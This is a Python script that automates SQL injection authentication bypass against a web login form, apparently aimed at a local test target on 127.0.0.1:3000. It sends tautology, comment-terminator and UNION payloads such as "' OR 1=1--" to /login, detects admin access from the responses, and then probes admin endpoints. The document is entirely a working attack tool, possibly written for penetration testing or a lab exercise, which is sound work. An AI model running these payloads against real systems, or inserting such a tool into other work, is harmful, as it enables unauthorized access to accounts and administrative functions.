import requests
from urllib.parse import urlparse
import re

# Target information
BASE_URL = "http://127.0.0.1:3000"
LOGIN_URL = f"{BASE_URL}/login"
ADMIN_URL = f"{BASE_URL}/admin"

# SQL injection payloads to test authentication bypass
test_payloads = [
    # Classic tautology bypasses
    ("' or '1'='1", "or '1'='1"),
    ("' OR 1=1--", "dummy"),
    ("admin'--", ""),
    ("' OR 1=1#", ""),
    # Admin role testing
    ("' OR role='admin'--", "dummy"),
    ("admin', '', 'admin'", "admin"),
    # Union-based injection attempts
    ("admin' UNION SELECT NULL,NULL,NULL--", "test"),
]

print("="*70)
print("SQL INJECTION AUTHENTICATION BYPASS TEST")
print("="*70)

# Step 1: Fetch login page to analyze form structure
print("\n[STEP 1] Analyzing login page structure...")
session = requests.Session()
try:
    r = session.get(LOGIN_URL)
    print(f"Status: {r.status_code}")
    
    # Extract form fields if any
    action_match = re.search(r'action=[\"\'](.+?)[\"\']', r.text)
    method_match = re.search(r'method=[\"\'](.+?)[\"\']', r.text)
    input_fields = re.findall(r'<input[^>]*name=[\"\'](\w+)[\"\'][^>]*>', r.text)
    
    if action_match:
        print(f"Form Action: {action_match.group(1)}")
    if method_match:
        print(f"Form Method: {method_match.group(1)}")
    if input_fields:
        print(f"Input Fields: {', '.join(input_fields)}")
    else:
        print("No standard form inputs found - testing common field names")
        
except Exception as e:
    print(f"Error fetching login page: {e}")

# Step 2: Test SQL injection payloads
print("\n[STEP 2] Testing SQL injection authentication bypass...")
success = False
admin_access = False
found_payload = None

for username, password in test_payloads:
    print(f"\nTrying: user='{username}' pass='{password}'")
    
    data = {
        'username': username,
        'password': password
    }
    
    try:
        r = session.post(LOGIN_URL, data=data)
        print(f"  Status: {r.status_code}")
        
        # Check for admin indicators in response
        if r.status_code == 200:
            content_lower = r.text.lower()
            admin_indicators = ['admin', 'dashboard', 'welcome admin', 'logged in', 'authenticated']
            user_indicators = ['user', 'login again', 'invalid', 'failed', 'error']
            
            has_admin_indicator = any(ind in content_lower for ind in admin_indicators)
            has_user_indicator = any(ind in content_lower for ind in user_indicators)
            
            print(f"  Response length: {len(r.text)} bytes")
            if has_admin_indicator:
                print(f"  [+] ADMIN ACCESS DETECTED!")
                success = True
                admin_access = True
                found_payload = (username, password)
                break
            elif not has_user_indicator:
                print(f"  [!] Potential successful login (no error indicators)")
                if len(r.text) > 500:  # Long response might be dashboard
                    success = True
                    found_payload = (username, password)
                    break
        else:
            print(f"  Status code suggests redirect/other: {r.status_code}")
            if r.status_code == 302 or r.status_code == 301:
                # Check redirect location
                if 'admin' in str(r.headers.get('Location', '')):
                    print(f"  [+] Redirect to admin panel!")
                    success = True
                    admin_access = True
                    found_payload = (username, password)
                    break
    except Exception as e:
        print(f"  Error: {e}")

# Step 3: If successful, explore admin area
if success and found_payload:
    print("\n[STEP 3] Exploring admin functionality...")
    
    # Test accessing protected endpoints
    protected_endpoints = ['/admin', '/dashboard', '/admin/users', '/api/admin']
    
    for endpoint in protected_endpoints:
        try:
            r = session.get(f"{BASE_URL}{endpoint}")
            print(f"  {endpoint}: {r.status_code} ({len(r.text)} bytes)")
        except Exception as e:
            print(f"  {endpoint}: Error - {e}")

print("\n" + "="*70)
if success and found_payload:
    print("VULNERABILITY CONFIRMED: SQL Injection Authentication Bypass")
    print(f"Working Payload: user='{found_payload[0]}' pass='{found_payload[1]}'")
else:
    print("No successful bypass found with tested payloads")
print("="*70)
